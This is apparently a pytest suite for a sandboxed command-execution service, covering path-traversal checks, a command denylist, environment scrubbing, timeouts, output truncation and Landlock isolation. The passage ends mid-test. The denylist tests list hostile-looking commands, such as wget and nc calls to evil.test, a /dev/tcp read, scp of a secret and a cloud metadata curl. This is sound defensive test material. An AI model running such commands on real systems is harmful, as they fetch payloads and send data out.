"""Tests for the isolated Sandbox Executor service.

These tests run real subprocesses inside per-test temporary work roots. They need no network:
the "network blocked" checks rely on the dead proxy env vars and the command denylist, which
behave the same everywhere. Landlock-only behaviour is checked with real syscalls only on Linux
hosts that support it; elsewhere the pure helpers are unit-tested.
"""

from __future__ import annotations

import asyncio
import base64
import json
import os
import shutil
import struct
import sys
import time
from pathlib import Path

import httpx
import pytest
from pydantic import ValidationError
from sandbox_executor import _launcher, landlock
from sandbox_executor import executor as executor_mod
from sandbox_executor.app import create_app
from sandbox_executor.executor import (
    TIMEOUT_EXIT_CODE,
    ForbiddenCommandError,
    InvalidInputError,
    PathTraversalError,
    SandboxConfig,
    SandboxExecutor,
    SandboxUnavailableError,
    build_sandbox_env,
    check_command,
    collect_output_files,
    force_rmtree,
    glob_matches,
    normalize_virtual_path,
    parse_rg_line,
    python_grep,
    resolve_in_workspace,
    truncate_tail,
)
from sandbox_executor.models import (
    ExecRequest,
    ExecResponse,
    GrepEngine,
    GrepRequest,
    IsolationMode,
)

LANDLOCK_ABI = landlock.abi_version()
HAS_RIPGREP = shutil.which("rg") is not None


def b64(data: str | bytes) -> str:
    raw = data.encode() if isinstance(data, str) else data
    return base64.b64encode(raw).decode("ascii")


def unb64(data: str) -> bytes:
    return base64.b64decode(data)


@pytest.fixture
def work_root(tmp_path: Path) -> Path:
    root = tmp_path / "jobs"
    root.mkdir()
    return root


@pytest.fixture
def sandbox(work_root: Path) -> SandboxExecutor:
    return SandboxExecutor(SandboxConfig(work_root=work_root, use_ripgrep=False))


def path_exists(path: str) -> bool:
    return os.path.exists(path)


def leftover_jobs(work_root: Path) -> list[str]:
    return sorted(p.name for p in work_root.iterdir())


# =============================================================================================
# Models
# =============================================================================================


class TestModels:
    def test_exec_request_defaults(self) -> None:
        req = ExecRequest(command="echo hi")
        assert req.files == {}
        assert req.timeout_seconds == 30
        assert req.max_output_bytes == 51_200
        assert req.max_output_lines == 2_000

    def test_exec_request_rejects_unknown_fields_such_as_user_id(self) -> None:
        with pytest.raises(ValidationError):
            ExecRequest.model_validate({"command": "echo", "user_id": "victim"})

    @pytest.mark.parametrize("timeout", [0, -1, 601])
    def test_exec_request_timeout_bounds(self, timeout: float) -> None:
        with pytest.raises(ValidationError):
            ExecRequest(command="echo", timeout_seconds=timeout)

    def test_exec_request_rejects_empty_command(self) -> None:
        with pytest.raises(ValidationError):
            ExecRequest(command="")

    def test_grep_request_defaults_and_bounds(self) -> None:
        req = GrepRequest(pattern="x")
        assert req.max_matches == 100
        assert req.path_glob is None
        with pytest.raises(ValidationError):
            GrepRequest(pattern="x", max_matches=0)

    def test_exec_response_isolation_mode_literal(self) -> None:
        resp = ExecResponse(
            exit_code=0,
            stdout="",
            stderr="",
            truncated=False,
            duration_ms=1,
            isolation_mode="landlock",
        )
        assert resp.isolation_mode is IsolationMode.LANDLOCK
        with pytest.raises(ValidationError):
            ExecResponse(
                exit_code=0,
                stdout="",
                stderr="",
                truncated=False,
                duration_ms=1,
                isolation_mode="docker",
            )


# =============================================================================================
# Path validation
# =============================================================================================


class TestPathValidation:
    @pytest.mark.parametrize(
        ("raw", "expected"),
        [
            ("a.txt", "a.txt"),
            ("./a.txt", "a.txt"),
            ("dir/sub/file.csv", "dir/sub/file.csv"),
            ("dir//file.csv", "dir/file.csv"),
            ("uploads/report.pdf/index.md", "uploads/report.pdf/index.md"),
            ("..hidden", "..hidden"),
            ("a..b/c", "a..b/c"),
        ],
    )
    def test_normalize_accepts_safe_paths(self, raw: str, expected: str) -> None:
        assert normalize_virtual_path(raw) == expected

    @pytest.mark.parametrize(
        "raw",
        [
            "",
            ".",
            "./",
            "..",
            "../escape.txt",
            "a/../../escape.txt",
            "a/b/../c",
            "/etc/passwd",
            "//etc/passwd",
            "C:/Windows/system32",
            "c:evil",
            "a\\..\\b",
            "dir\\file",
            "a/\x00b",
            "x/" + "y" * 256,
        ],
    )
    def test_normalize_rejects_dangerous_paths(self, raw: str) -> None:
        with pytest.raises(PathTraversalError):
            normalize_virtual_path(raw)

    def test_resolve_rejects_symlinked_parent(self, tmp_path: Path) -> None:
        outside = tmp_path / "outside"
        outside.mkdir()
        root = tmp_path / "root"
        root.mkdir()
        (root / "link").symlink_to(outside, target_is_directory=True)
        with pytest.raises(PathTraversalError):
            resolve_in_workspace(root, "link/file.txt")

    def test_resolve_rejects_symlink_target(self, tmp_path: Path) -> None:
        root = tmp_path / "root"
        root.mkdir()
        (root / "f").symlink_to("/etc/passwd")
        with pytest.raises(PathTraversalError):
            resolve_in_workspace(root, "f")

    def test_resolve_returns_path_inside_root(self, tmp_path: Path) -> None:
        assert resolve_in_workspace(tmp_path, "a/b.txt") == tmp_path / "a" / "b.txt"

    async def test_exec_rejects_traversal_before_touching_disk(
        self, sandbox: SandboxExecutor, work_root: Path
    ) -> None:
        for bad in ["../evil.sh", "/etc/cron.d/evil", "ok/../../evil"]:
            with pytest.raises(PathTraversalError):
                await sandbox.execute(ExecRequest(command="true", files={bad: b64("x")}))
        assert leftover_jobs(work_root) == []

    async def test_grep_rejects_traversal(self, sandbox: SandboxExecutor) -> None:
        with pytest.raises(PathTraversalError):
            await sandbox.grep(GrepRequest(pattern="x", files={"../x": b64("x")}))

    async def test_conflicting_input_paths_rejected_and_cleaned(
        self, sandbox: SandboxExecutor, work_root: Path
    ) -> None:
        with pytest.raises(InvalidInputError):
            await sandbox.execute(
                ExecRequest(command="true", files={"a": b64("file"), "a/b": b64("nested")})
            )
        assert leftover_jobs(work_root) == []

    async def test_duplicate_paths_after_normalisation_rejected(
        self, sandbox: SandboxExecutor
    ) -> None:
        with pytest.raises(InvalidInputError, match="duplicate"):
            await sandbox.execute(
                ExecRequest(command="true", files={"a/b.txt": b64("1"), "./a//b.txt": b64("2")})
            )

    async def test_invalid_base64_rejected(self, sandbox: SandboxExecutor) -> None:
        with pytest.raises(InvalidInputError, match="base64"):
            await sandbox.execute(ExecRequest(command="true", files={"a.txt": "not base64!!"}))

    async def test_input_size_limit(self, work_root: Path) -> None:
        sb = SandboxExecutor(SandboxConfig(work_root=work_root, max_input_bytes=10))
        with pytest.raises(InvalidInputError, match="exceed"):
            await sb.execute(ExecRequest(command="true", files={"a": b64("x" * 11)}))

    async def test_input_file_count_limit(self, work_root: Path) -> None:
        sb = SandboxExecutor(SandboxConfig(work_root=work_root, max_input_files=2))
        files = {f"f{i}": b64("x") for i in range(3)}
        with pytest.raises(InvalidInputError, match="too many"):
            await sb.execute(ExecRequest(command="true", files=files))


# =============================================================================================
# Normal execution & file materialisation / collection
# =============================================================================================


class TestExecution:
    async def test_bash_command(self, sandbox: SandboxExecutor) -> None:
        resp = await sandbox.execute(ExecRequest(command="echo hello; echo oops >&2; exit 3"))
        assert resp.exit_code == 3
        assert resp.stdout == "hello\n"
        assert resp.stderr == "oops\n"
        assert resp.truncated is False
        assert resp.timed_out is False
        assert resp.full_output_artifact_bytes_b64 is None
        assert resp.duration_ms >= 0
        expected_mode = (
            IsolationMode.LANDLOCK if LANDLOCK_ABI >= 1 else IsolationMode.EPHEMERAL_SUBPROCESS
        )
        assert resp.isolation_mode is expected_mode

    async def test_python_script_reads_materialised_csv(self, sandbox: SandboxExecutor) -> None:
        script = (
            "import csv, json\n"
            "rows = list(csv.DictReader(open('data/sales.csv')))\n"
            "total = sum(int(r['amount']) for r in rows)\n"
            "print(json.dumps({'total': total, 'n': len(rows)}))\n"
        )
        resp = await sandbox.execute(
            ExecRequest(
                command="python analyze.py",
                files={
                    "analyze.py": b64(script),
                    "data/sales.csv": b64("region,amount\nnorth,10\nsouth,32\n"),
                },
            )
        )
        assert resp.exit_code == 0, resp.stderr
        assert json.loads(resp.stdout) == {"total": 42, "n": 2}
        # Unmodified inputs are not echoed back.
        assert resp.created_files == {}

    async def test_python_traceback_preserved_in_stderr(self, sandbox: SandboxExecutor) -> None:
        resp = await sandbox.execute(ExecRequest(command="python -c 'raise ValueError(\"boom\")'"))
        assert resp.exit_code == 1
        assert "ValueError: boom" in resp.stderr

    async def test_collects_new_and_modified_files(self, sandbox: SandboxExecutor) -> None:
        script = (
            "import json, os\n"
            "os.makedirs('out/charts', exist_ok=True)\n"
            "json.dump({'type': 'bar', 'data': [1, 2]}, open('out/charts/chart.json', 'w'))\n"
            "open('result.csv', 'w').write('a,b\\n1,2\\n')\n"
            "open('notes.txt', 'a').write('appended\\n')\n"
        )
        resp = await sandbox.execute(
            ExecRequest(
                command="python gen.py",
                files={
                    "gen.py": b64(script),
                    "notes.txt": b64("original\n"),
                    "untouched.txt": b64("same"),
                },
            )
        )
        assert resp.exit_code == 0, resp.stderr
        assert set(resp.created_files) == {"out/charts/chart.json", "result.csv", "notes.txt"}
        assert json.loads(unb64(resp.created_files["out/charts/chart.json"])) == {
            "type": "bar",
            "data": [1, 2],
        }
        assert unb64(resp.created_files["result.csv"]) == b"a,b\n1,2\n"
        assert unb64(resp.created_files["notes.txt"]) == b"original\nappended\n"

    async def test_binary_files_roundtrip(self, sandbox: SandboxExecutor) -> None:
        payload = bytes(range(256))
        resp = await sandbox.execute(
            ExecRequest(command="cp blob.bin copy.bin", files={"blob.bin": b64(payload)})
        )
        assert resp.exit_code == 0
        assert unb64(resp.created_files["copy.bin"]) == payload

    async def test_tmpdir_files_are_not_collected(self, sandbox: SandboxExecutor) -> None:
        resp = await sandbox.execute(
            ExecRequest(command='echo scratch > "$TMPDIR/scratch.txt" && echo ok > keep.txt')
        )
        assert resp.exit_code == 0
        assert set(resp.created_files) == {"keep.txt"}

    async def test_symlinks_created_by_job_are_never_collected(
        self, sandbox: SandboxExecutor
    ) -> None:
        resp = await sandbox.execute(
            ExecRequest(
                command=(
                    "ln -s /etc/passwd leak.txt; ln -s / rootdir; "
                    "mkdir d && ln -s /etc/hosts d/hosts; echo safe > real.txt"
                )
            )
        )
        assert resp.exit_code == 0, resp.stderr
        assert set(resp.created_files) == {"real.txt"}

    async def test_collection_limits_report_skipped_files(self, work_root: Path) -> None:
        sb = SandboxExecutor(
            SandboxConfig(work_root=work_root, use_ripgrep=False, max_collected_files=2)
        )
        resp = await sb.execute(ExecRequest(command="for i in 1 2 3 4; do echo $i > f$i; done"))
        assert len(resp.created_files) == 2
        assert len(resp.skipped_files) == 2
        assert set(resp.created_files) | set(resp.skipped_files) == {"f1", "f2", "f3", "f4"}

    async def test_collection_byte_budget(self, work_root: Path) -> None:
        sb = SandboxExecutor(
            SandboxConfig(work_root=work_root, use_ripgrep=False, max_collected_bytes=100)
        )
        resp = await sb.execute(
            ExecRequest(command="head -c 60 /dev/zero > a; head -c 60 /dev/zero > b")
        )
        assert set(resp.created_files) == {"a"}
        assert resp.skipped_files == ["b"]

    async def test_pycache_is_not_collected(self, sandbox: SandboxExecutor) -> None:
        resp = await sandbox.execute(
            ExecRequest(
                command='python -B -c \'import os; os.makedirs("__pycache__"); '
                'open("__pycache__/x.pyc","w").write("x")\''
            )
        )
        assert resp.exit_code == 0, resp.stderr
        assert resp.created_files == {}

    async def test_signal_exit_code_uses_shell_convention(self, sandbox: SandboxExecutor) -> None:
        resp = await sandbox.execute(ExecRequest(command="kill -TERM $$"))
        assert resp.exit_code == 128 + 15

    async def test_stdin_is_closed(self, sandbox: SandboxExecutor) -> None:
        resp = await sandbox.execute(ExecRequest(command="cat; echo done", timeout_seconds=5))
        assert resp.exit_code == 0
        assert resp.stdout == "done\n"
        assert resp.timed_out is False

    def test_collect_output_files_ignores_unchanged(self, tmp_path: Path) -> None:
        (tmp_path / "a").write_text("x")
        import hashlib

        baseline = {"a": hashlib.sha256(b"x").hexdigest()}
        created, skipped = collect_output_files(tmp_path, baseline, max_files=10, max_bytes=1_000)
        assert created == {} and skipped == []


# =============================================================================================
# Command policy & network isolation
# =============================================================================================


class TestCommandPolicy:
    @pytest.mark.parametrize(
        "command",
        [
            "pip install pandas",
            "pip3 install --user requests",
            "pip3.12 install x",
            "python -m pip install requests",
            "python3 -m  pip download x",
            "uv pip install requests",
            "uv add httpx",
            "uvx ruff",
            "conda install numpy",
            "npm install left-pad",
            "apt-get install -y curl",
            "curl https://example.com",
            "/usr/bin/curl -s http://169.254.169.254/latest/meta-data",
            "wget http://evil.test/payload",
            "nc -l 4444",
            "echo hi | nc evil.test 80",
            "ncat evil 1",
            "ssh user@host",
            "scp secret host:/tmp",
            "socat - TCP:host:80",
            "cat < /dev/tcp/10.0.0.1/80",
            "python x.py && curl evil",
            "$(wget -qO- x)",
        ],
    )
    def test_forbidden_commands(self, command: str) -> None:
        with pytest.raises(ForbiddenCommandError):
            check_command(command)

    @pytest.mark.parametrize(
        "command",
        [
            "python analyze.py",
            "echo pipeline sync func",
            "cat curling.txt",
            "ls ncdata/",
            "python -c 'print(\"pipe\")'",
            "grep -r install docs.md",
            "python my-nc.py",
            "cat file.ssh_key_notes",
        ],
    )
    def test_allowed_commands(self, command: str) -> None:
        check_command(command)

    async def test_forbidden_command_never_runs(
        self, sandbox: SandboxExecutor, work_root: Path
    ) -> None:
        with pytest.raises(ForbiddenCommandError):
            await sandbox.execute(ExecRequest(command="pip install requests"))
        assert leftover_jobs(work_root) == []

    async def test_environment_is_allowlisted(
        self, sandbox: SandboxExecutor, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setenv("SANDBOX_TEST_SECRET", "s3cr3t")
        monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "aws-secret")
        monkeypatch.setenv("HTTP_PROXY", "http://corp-proxy:3128")
        monkeypatch.setenv("https_proxy", "http://corp-proxy:3128")
        script = "import json, os; print(json.dumps(dict(os.environ)))"
        resp = await sandbox.execute(ExecRequest(command=f"python -c '{script}'"))
        assert resp.exit_code == 0, resp.stderr
        env = json.loads(resp.stdout)
        assert "SANDBOX_TEST_SECRET" not in env
        assert "AWS_SECRET_ACCESS_KEY" not in env
        assert "s3cr3t" not in resp.stdout
        assert env["NO_NETWORK"] == "1"
        for key in ("HTTP_PROXY", "HTTPS_PROXY", "http_proxy", "https_proxy", "ALL_PROXY"):
            assert env[key] == "http://127.0.0.1:0"
        assert env["PIP_NO_INDEX"] == "1"
        assert env["HOME"].endswith("/work")
        assert "/job_" in env["TMPDIR"]

    def test_build_sandbox_env_has_no_inherited_values(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setenv("DATABASE_URL", "postgres://secret")
        env = build_sandbox_env(tmp_path / "work", tmp_path / "tmp")
        assert "DATABASE_URL" not in env
        assert env["HTTPS_PROXY"] == "http://127.0.0.1:0"
        assert env["PATH"].split(os.pathsep)[0] == os.path.dirname(sys.executable)

    async def test_http_from_python_is_routed_to_dead_proxy(self, sandbox: SandboxExecutor) -> None:
        # urllib honours the proxy env vars; 127.0.0.1:0 refuses immediately, no real network.
        script = (
            "import urllib.request\n"
            "try:\n"
            "    urllib.request.urlopen('http://example.com/', timeout=5)\n"
            "    print('REACHED')\n"
            "except Exception as exc:\n"
            "    print('BLOCKED', type(exc).__name__)\n"
        )
        resp = await sandbox.execute(
            ExecRequest(command="python net.py", files={"net.py": b64(script)}, timeout_seconds=10)
        )
        assert resp.exit_code == 0, resp.stderr
        assert resp.stdout.startswith("BLOCKED")

    async def test_indirect_pip_install_cannot_reach_index(self, sandbox: SandboxExecutor) -> None:
        # Bypassing the denylist via a script still fails: no index, offline, dead proxies.
        script = (
            "import subprocess, sys\n"
            "r = subprocess.run([sys.executable, '-m', 'p' + 'ip', 'install', 'requests-mock'],\n"
            "                   capture_output=True, text=True)\n"
            "print('RC', r.returncode)\n"
        )
        resp = await sandbox.execute(
            ExecRequest(command="python x.py", files={"x.py": b64(script)}, timeout_seconds=20)
        )
        assert resp.exit_code == 0, resp.stderr
        assert "RC 0" not in resp.stdout


# =============================================================================================
# Timeouts & process cleanup
# =============================================================================================


class TestTimeouts:
    async def test_timeout_kills_command(self, sandbox: SandboxExecutor, work_root: Path) -> None:
        started = time.monotonic()
        resp = await sandbox.execute(
            ExecRequest(command="echo before; sleep 30; echo after", timeout_seconds=0.5)
        )
        elapsed = time.monotonic() - started
        assert elapsed < 5
        assert resp.timed_out is True
        assert resp.exit_code == TIMEOUT_EXIT_CODE
        assert resp.stdout == "before\n"
        assert "timed out" in resp.stderr
        assert leftover_jobs(work_root) == []

    async def test_timeout_kills_python_busy_loop(self, sandbox: SandboxExecutor) -> None:
        started = time.monotonic()
        resp = await sandbox.execute(
            ExecRequest(command="python -c 'while True: pass'", timeout_seconds=0.5)
        )
        assert time.monotonic() - started < 5
        assert resp.timed_out is True

    async def test_background_children_are_killed_and_do_not_block(
        self, sandbox: SandboxExecutor
    ) -> None:
        started = time.monotonic()
        resp = await sandbox.execute(
            ExecRequest(command="sleep 300 & echo $! > bg.pid; echo done", timeout_seconds=20)
        )
        assert time.monotonic() - started < 5
        assert resp.exit_code == 0
        assert resp.timed_out is False
        assert resp.stdout == "done\n"
        pid = int(unb64(resp.created_files["bg.pid"]).decode().strip())
        deadline = time.monotonic() + 3
        while time.monotonic() < deadline:
            try:
                os.kill(pid, 0)
            except ProcessLookupError:
                break
            await asyncio.sleep(0.05)
        else:
            pytest.fail(f"background child {pid} survived the job")

    async def test_cancellation_kills_process_and_cleans_up(
        self, sandbox: SandboxExecutor, work_root: Path
    ) -> None:
        task = asyncio.create_task(
            sandbox.execute(ExecRequest(command="sleep 30", timeout_seconds=30))
        )
        await asyncio.sleep(0.5)
        task.cancel()
        with pytest.raises(asyncio.CancelledError):
            await task
        assert leftover_jobs(work_root) == []


# =============================================================================================
# Dual-limit truncation
# =============================================================================================


class TestTruncation:
    @pytest.mark.parametrize(
        ("text", "max_lines", "max_bytes", "expected", "truncated"),
        [
            ("", 10, 100, "", False),
            ("a\nb\nc\n", 10, 100, "a\nb\nc\n", False),
            ("a\nb\nc\n", 2, 100, "b\nc\n", True),
            ("a\nb\nc", 2, 100, "b\nc", True),
            ("a\nb\nc\n", 3, 100, "a\nb\nc\n", False),
            ("1111\n2222\n3333\n", 10, 10, "2222\n3333\n", True),  # cut on a line boundary
            ("1111\n2222\n3333\n", 10, 8, "3333\n", True),  # partial first line dropped
            ("\n\n\n", 2, 100, "\n\n", True),
        ],
    )
    def test_truncate_tail_cases(
        self, text: str, max_lines: int, max_bytes: int, expected: str, truncated: bool
    ) -> None:
        assert truncate_tail(text, max_lines, max_bytes) == (expected, truncated)

    def test_truncate_tail_single_long_line_keeps_tail_bytes(self) -> None:
        out, truncated = truncate_tail("x" * 100 + "END", 10, 10)
        assert truncated is True
        assert out.endswith("END")
        assert len(out.encode()) <= 10

    def test_truncate_tail_never_splits_utf8(self) -> None:
        out, truncated = truncate_tail("é" * 100, 10, 11)  # 2 bytes each, odd budget
        assert truncated is True
        assert set(out) == {"é"}
        assert len(out.encode()) <= 11

    async def test_line_limit_keeps_tail_and_returns_full_output(
        self, sandbox: SandboxExecutor
    ) -> None:
        resp = await sandbox.execute(ExecRequest(command="seq 1 5000"))
        assert resp.exit_code == 0
        assert resp.truncated is True
        lines = resp.stdout.splitlines()
        assert len(lines) == 2_000
        assert lines[0] == "3001" and lines[-1] == "5000"
        assert resp.full_output_artifact_bytes_b64 is not None
        full = unb64(resp.full_output_artifact_bytes_b64).decode().splitlines()
        assert full == [str(i) for i in range(1, 5001)]

    async def test_byte_limit_keeps_tail(self, sandbox: SandboxExecutor) -> None:
        # 1,500 lines * 101 bytes ~= 150 KB: under the line limit but over 50 KB.
        resp = await sandbox.execute(
            ExecRequest(command="python -c \"[print(f'{i:04d}' + 'x' * 96) for i in range(1500)]\"")
        )
        assert resp.exit_code == 0, resp.stderr
        assert resp.truncated is True
        assert len(resp.stdout.encode()) <= 51_200
        assert resp.stdout.endswith("1499" + "x" * 96 + "\n")
        assert resp.stdout.startswith(tuple("0123456789"))  # starts at a whole line
        full = unb64(resp.full_output_artifact_bytes_b64 or "")
        assert full.count(b"\n") == 1500

    async def test_custom_limits_apply_to_stderr_too(self, sandbox: SandboxExecutor) -> None:
        resp = await sandbox.execute(
            ExecRequest(command="seq 1 10; seq 1 10 >&2", max_output_lines=3)
        )
        assert resp.stdout == "8\n9\n10\n"
        assert resp.stderr == "8\n9\n10\n"
        assert resp.truncated is True
        full = unb64(resp.full_output_artifact_bytes_b64 or "").decode()
        assert "=== stdout ===" in full and "=== stderr ===" in full

    async def test_small_output_not_truncated(self, sandbox: SandboxExecutor) -> None:
        resp = await sandbox.execute(ExecRequest(command="seq 1 2000"))
        assert resp.truncated is False
        assert resp.full_output_artifact_bytes_b64 is None
        assert len(resp.stdout.splitlines()) == 2000

    async def test_capture_cap_bounds_memory(self, work_root: Path) -> None:
        sb = SandboxExecutor(
            SandboxConfig(work_root=work_root, use_ripgrep=False, max_capture_bytes=1_024)
        )
        resp = await sb.execute(
            ExecRequest(command="seq 1 100000", max_output_bytes=10_000_000, max_output_lines=10**6)
        )
        assert resp.truncated is True
        assert len(resp.stdout.encode()) <= 1_024
        assert resp.stdout.endswith("100000\n")
        full = unb64(resp.full_output_artifact_bytes_b64 or "")
        assert full.startswith(b"[... ") and b"earlier bytes dropped" in full


# =============================================================================================
# Ephemeral workspace guarantees
# =============================================================================================


class TestEphemeralCleanup:
    async def test_no_state_leaks_between_calls(
        self, sandbox: SandboxExecutor, work_root: Path
    ) -> None:
        first = await sandbox.execute(
            ExecRequest(command="echo secret > persisted.txt; pwd", files={"in.txt": b64("x")})
        )
        assert first.exit_code == 0
        assert leftover_jobs(work_root) == []
        first_dir = first.stdout.strip()
        assert not path_exists(first_dir)

        second = await sandbox.execute(
            ExecRequest(command="ls -A; test -e persisted.txt && echo LEAK || echo CLEAN; pwd")
        )
        assert second.stdout.splitlines()[0] == "CLEAN"
        assert second.stdout.strip().splitlines()[-1] != first_dir
        assert leftover_jobs(work_root) == []

    async def test_cleanup_after_failure_and_timeout(
        self, sandbox: SandboxExecutor, work_root: Path
    ) -> None:
        await sandbox.execute(ExecRequest(command="touch x; exit 1"))
        await sandbox.execute(ExecRequest(command="touch x; sleep 10", timeout_seconds=0.3))
        assert leftover_jobs(work_root) == []

    async def test_cleanup_survives_permission_tricks(
        self, sandbox: SandboxExecutor, work_root: Path
    ) -> None:
        resp = await sandbox.execute(
            ExecRequest(
                command="mkdir -p locked/inner && touch locked/inner/f && "
                "chmod 000 locked/inner && chmod 500 locked && chmod 500 ."
            )
        )
        assert resp.exit_code == 0, resp.stderr
        assert leftover_jobs(work_root) == []

    async def test_concurrent_jobs_are_isolated(
        self, sandbox: SandboxExecutor, work_root: Path
    ) -> None:
        async def run(i: int):
            return await sandbox.execute(
                ExecRequest(
                    command=f"echo {i} > mine_{i}.txt; sleep 0.2; ls",
                    files={f"input_{i}.txt": b64(str(i))},
                )
            )

        results = await asyncio.gather(*(run(i) for i in range(6)))
        for i, resp in enumerate(results):
            assert resp.exit_code == 0
            assert set(resp.created_files) == {f"mine_{i}.txt"}
            assert sorted(resp.stdout.split()) == sorted([f"input_{i}.txt", f"mine_{i}.txt"])
        assert leftover_jobs(work_root) == []

    def test_force_rmtree_missing_path_is_noop(self, tmp_path: Path) -> None:
        force_rmtree(tmp_path / "does-not-exist")

    def test_force_rmtree_does_not_follow_symlinks(self, tmp_path: Path) -> None:
        precious = tmp_path / "precious"
        precious.mkdir()
        (precious / "keep.txt").write_text("keep")
        job = tmp_path / "job"
        job.mkdir()
        (job / "link").symlink_to(precious, target_is_directory=True)
        force_rmtree(job)
        assert not job.exists()
        assert (precious / "keep.txt").read_text() == "keep"


# =============================================================================================
# Landlock helper
# =============================================================================================


class TestLandlock:
    def test_abi_version_zero_off_linux(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(landlock.sys, "platform", "darwin")
        assert landlock.abi_version() == 0

    @pytest.mark.parametrize(
        ("abi", "has_refer", "has_truncate", "has_ioctl", "net", "scoped", "size"),
        [
            (0, False, False, False, 0, 0, 8),
            (1, False, False, False, 0, 0, 8),
            (2, True, False, False, 0, 0, 8),
            (3, True, True, False, 0, 0, 8),
            (4, True, True, False, 3, 0, 16),
            (5, True, True, True, 3, 0, 16),
            (6, True, True, True, 3, 3, 24),
        ],
    )
    def test_masks_and_struct_layout(
        self,
        abi: int,
        has_refer: bool,
        has_truncate: bool,
        has_ioctl: bool,
        net: int,
        scoped: int,
        size: int,
    ) -> None:
        fs = landlock.handled_fs_mask(abi)
        if abi >= 1:
            assert fs & landlock.ACCESS_FS_WRITE_FILE
            assert fs & landlock.ACCESS_FS_MAKE_SYM
        else:
            assert fs == 0
        assert bool(fs & landlock.ACCESS_FS_REFER) is has_refer
        assert bool(fs & landlock.ACCESS_FS_TRUNCATE) is has_truncate
        assert bool(fs & landlock.ACCESS_FS_IOCTL_DEV) is has_ioctl
        assert landlock.handled_net_mask(abi) == net
        assert landlock.scoped_mask(abi) == scoped
        packed = landlock.pack_ruleset_attr(abi)
        assert len(packed) == size
        assert struct.unpack_from("=Q", packed)[0] == fs

    def test_path_beneath_attr_is_packed(self) -> None:
        packed = landlock.pack_path_beneath_attr(landlock.READ_ONLY_RIGHTS, 7)
        assert len(packed) == 12
        assert struct.unpack("=Qi", packed) == (landlock.READ_ONLY_RIGHTS, 7)

    def test_read_only_rights_exclude_writes(self) -> None:
        assert not landlock.READ_ONLY_RIGHTS & landlock.ACCESS_FS_WRITE_FILE
        assert not landlock.READ_ONLY_RIGHTS & landlock.ACCESS_FS_MAKE_REG
        assert not landlock.READ_ONLY_RIGHTS & landlock.ACCESS_FS_REMOVE_FILE

    def test_restrict_to_raises_when_unsupported(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(landlock, "abi_version", lambda: 0)
        with pytest.raises(landlock.LandlockError):
            landlock.restrict_to(["/tmp"])

    def test_require_landlock_refuses_fallback(
        self, monkeypatch: pytest.MonkeyPatch, work_root: Path
    ) -> None:
        monkeypatch.setattr(executor_mod.landlock, "abi_version", lambda: 0)
        with pytest.raises(SandboxUnavailableError):
            SandboxExecutor(SandboxConfig(work_root=work_root, require_landlock=True))

    def test_graceful_fallback_mode(self, monkeypatch: pytest.MonkeyPatch, work_root: Path) -> None:
        monkeypatch.setattr(executor_mod.landlock, "abi_version", lambda: 0)
        sb = SandboxExecutor(SandboxConfig(work_root=work_root))
        assert sb.isolation_mode is IsolationMode.EPHEMERAL_SUBPROCESS
        assert sb._launcher_config(work_root, 1.0)["landlock"] is False

    def test_landlock_mode_selected_when_supported(
        self, monkeypatch: pytest.MonkeyPatch, work_root: Path
    ) -> None:
        monkeypatch.setattr(executor_mod.landlock, "abi_version", lambda: 4)
        verified: list[Path | None] = []
        monkeypatch.setattr(
            executor_mod.landlock,
            "verify_enforcement",
            lambda root, **_kw: verified.append(root) or 4,
        )
        sb = SandboxExecutor(SandboxConfig(work_root=work_root, require_landlock=True))
        assert verified == [work_root]  # startup self-check ran
        assert sb.isolation_mode is IsolationMode.LANDLOCK
        cfg = sb._launcher_config(work_root / "job_x", 2.5)
        assert cfg["landlock"] is True
        assert cfg["rw_paths"] == [str(work_root / "job_x")]
        assert "/usr" in cfg["ro_paths"] and sys.prefix in cfg["ro_paths"]
        assert cfg["rlimits"]["cpu"] == 4
        assert cfg["rlimits"]["core"] == 0

    def test_launcher_fails_closed_when_landlock_cannot_be_applied(
        self, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        monkeypatch.setattr(landlock, "abi_version", lambda: 0)
        cfg = json.dumps({"landlock": True, "rw_paths": [], "ro_paths": [], "dev_paths": []})
        rc = _launcher.main([cfg, "--", "/bin/echo", "SHOULD-NOT-RUN"])
        assert rc == _launcher.SETUP_FAILURE_EXIT_CODE
        assert "isolation setup failed" in capsys.readouterr().err

    @pytest.mark.parametrize("argv", [[], ["{}"], ["{}", "x", "echo"], ["not-json", "--", "true"]])
    def test_launcher_rejects_bad_invocations(self, argv: list[str]) -> None:
        assert _launcher.main(argv) == _launcher.SETUP_FAILURE_EXIT_CODE

    @pytest.mark.skipif(LANDLOCK_ABI < 1, reason="requires a Linux kernel with Landlock")
    async def test_landlock_blocks_writes_outside_job_dir(
        self, sandbox: SandboxExecutor, tmp_path: Path
    ) -> None:
        target = tmp_path / "outside.txt"
        resp = await sandbox.execute(
            ExecRequest(command=f"echo pwned > {target}; echo inside > ok.txt")
        )
        assert resp.isolation_mode is IsolationMode.LANDLOCK
        assert not target.exists()
        assert "ok.txt" in resp.created_files

    @pytest.mark.skipif(LANDLOCK_ABI < 4, reason="requires Landlock ABI >= 4 (TCP rules)")
    async def test_landlock_denies_tcp_connect(self, sandbox: SandboxExecutor) -> None:
        script = (
            "import socket\n"
            "s = socket.socket()\n"
            "try:\n"
            "    s.connect(('127.0.0.1', 9))\n"
            "except PermissionError:\n"
            "    print('DENIED')\n"
            "except OSError as exc:\n"
            "    print('OTHER', exc)\n"
        )
        resp = await sandbox.execute(
            ExecRequest(command="python s.py", files={"s.py": b64(script)})
        )
        assert resp.stdout.strip() == "DENIED"


# =============================================================================================
# Grep
# =============================================================================================

GREP_FILES = {
    "docs/a.md": b64("alpha\nBeta line\nTODO: fix alpha\n"),
    "docs/b.txt": b64("nothing here\nalpha again\n"),
    "src/main.py": b64("def alpha():\n    return 1\r\n"),
    "bin/blob.bin": b64(b"\x00\x01alpha\x00"),
}


class TestGrep:
    async def test_python_grep_basic(self, sandbox: SandboxExecutor) -> None:
        resp = await sandbox.grep(GrepRequest(pattern="alpha", files=GREP_FILES))
        assert resp.engine is GrepEngine.PYTHON
        assert resp.truncated is False
        assert [(m.path, m.line_number, m.line) for m in resp.matches] == [
            ("docs/a.md", 1, "alpha"),
            ("docs/a.md", 3, "TODO: fix alpha"),
            ("docs/b.txt", 2, "alpha again"),
